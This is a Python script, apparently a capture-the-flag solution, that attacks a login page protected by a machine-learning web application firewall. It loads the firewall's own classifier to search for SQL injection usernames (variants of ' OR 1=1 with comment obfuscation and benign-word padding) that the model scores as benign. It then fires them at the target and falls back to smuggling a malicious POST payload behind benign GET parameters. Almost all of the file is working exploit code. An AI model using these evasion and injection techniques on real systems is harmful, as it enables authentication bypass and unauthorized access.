import re
import sys
import time
from pathlib import Path

import joblib
import requests

MODEL_PATH = Path("ai_waf_model.pkl")
VECT_PATH = Path("tfidf_vectorizer.pkl")
TARGET = "http://10.100.0.11:30008/"

def custom_tokenizer(text: str):
    # Must match the tokenizer used during training so the pickle can load
    return re.findall(r"[A-Za-z0-9_]+|[^\sA-Za-z0-9_]", text)


def load_model():
    clf = joblib.load(MODEL_PATH)
    vec = joblib.load(VECT_PATH)
    return clf, vec


def is_allowed(clf, vec, text: str) -> bool:
    X = vec.transform([text])
    pred = clf.predict(X)
    # Model labels: 1 = malicious (blocked), 0 = benign
    return int(pred[0]) == 0


def pick_bypass_payloads(clf, vec):
    # Systematically generate candidate username payloads attempting SQLi
    base_ops = ["OR", "or", "oR", "Or", "||"]
    bool_exprs = [
        "1=1",
        "2>1",
        "2>=2",
        "1<2",
        "0x31=0x31",
        "TRUE",
    ]

    comments = [" -- ", " # ", " /*x*/ ", " "]
    sep_variants = [
        " ",
        "/**/",
        "\t",
        "\n",
        "\r\n",
    ]

    def obf_tokens(s: str):
        # Insert comment-style separators between characters to break n-grams
        out = []
        for ch in s:
            out.append(ch)
            out.append("/**/")
        return "".join(out)

    candidates = set()
    # Numeric-based expressions avoid extra quotes inside the injected condition
    for op in base_ops:
        for be in bool_exprs:
            for sep in sep_variants:
                for c in comments:
                    candidates.add(f"'{sep}{op}{sep}{be}{c}")

    # Add heavily obfuscated versions
    for be in bool_exprs:
        candidates.add("' " + obf_tokens("OR") + " " + obf_tokens(be) + " #")
        candidates.add("' " + obf_tokens("||") + " " + obf_tokens(be) + " -- ")

    allowed = []
    for u in sorted(candidates):
        # Keep password simple and benign; it is parsed too by the WAF
        pw = "x"
        if is_allowed(clf, vec, u) and is_allowed(clf, vec, pw):
            allowed.append((u, pw))
    # Adversarial padding with benign tokens inside SQL comments to flip classification
    if not allowed:
        benign_words = [
            "hello","world","weather","music","library","python","flask","coffee","garden","sunshine",
            "desk","window","notebook","river","mountain","forest","picture","ocean","friend","smile"
        ]
        base = "' || 1=1 "
        for k in range(5, 101, 5):  # try increasing padding sizes
            pad = " ".join(benign_words[:min(k, len(benign_words))])
            crafted = f"{base}/* {pad} */ #"
            pw = "x"
            if is_allowed(clf, vec, crafted) and is_allowed(clf, vec, pw):
                allowed.append((crafted, pw))
                break
    return allowed


def attempt_login(url: str, username: str, password: str):
    try:
        r = requests.post(url, data={"username": username, "password": password}, timeout=10)
        return r.status_code, r.text
    except Exception as e:
        return None, str(e)

def attempt_dual_source_bypass(url: str, get_safe: dict, post_mal: dict):
    """Bypass WAF by sending benign GET parameters and malicious POST form.
    Flask's request.values prefers request.args over request.form; the WAF
    scans request.values.to_dict() and will see only GET values for duplicate keys.
    The route then reads request.form[...] which retrieves the POST malicious values.
    """
    try:
        r = requests.post(url, params=get_safe, data=post_mal, timeout=10)
        return r.status_code, r.text
    except Exception as e:
        return None, str(e)


def extract_flag(html: str):
    m = re.search(r"Here is your flag:\s*([A-Z0-9{}_-]+)", html)
    if m:
        return m.group(1)
    return None


def main():
    clf, vec = load_model()
    allowed = pick_bypass_payloads(clf, vec)

    print(f"[+] Found {len(allowed)} payload(s) classified as benign by AI-WAF")
    for idx, (u, p) in enumerate(allowed, 1):
        print(f"  {idx:02d}. username={u!r} password={p!r}")

    if not allowed:
        print("[!] No model-only benign payloads. Will try dual-source bypass.")

    # Try candidates in order until success
    for u, p in allowed:
        print(f"[+] Trying payload -> username={u!r}")
        status, body = attempt_login(TARGET, u, p)
        if status is None:
            print(f"[!] Request error: {body}")
            continue
        print(f"    HTTP {status}")
        if status == 200 and "Login successful!" in body:
            flag = extract_flag(body)
            print(f"[+] Success! Flag: {flag}")
            return 0
        elif status == 403:
            print("    Blocked by AI-WAF at runtime.")
        else:
            print("    No success; trying next payload.")

    print("[!] Exhausted candidates without success.")
    print("[+] Trying parameter-source smuggling (GET benign + POST malicious)...")
    get_safe = {"username": "guest", "password": "guest"}
    # Known working SQLi payload (MariaDB/MySQL): close string, OR true, comment rest
    post_mal = {"username": "' OR 1=1 #", "password": "x"}
    status, body = attempt_dual_source_bypass(TARGET, get_safe, post_mal)
    if status is None:
        print(f"[!] Request error: {body}")
        return 1
    print(f"    HTTP {status}")
    if status == 200 and "Login successful!" in body:
        flag = extract_flag(body)
        print(f"[+] Success via dual-source! Flag: {flag}")
        return 0
    elif status == 403:
        print("    Still blocked (unexpected if WAF merges sources incorrectly).")
    else:
        print("    Dual-source attempt did not succeed.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
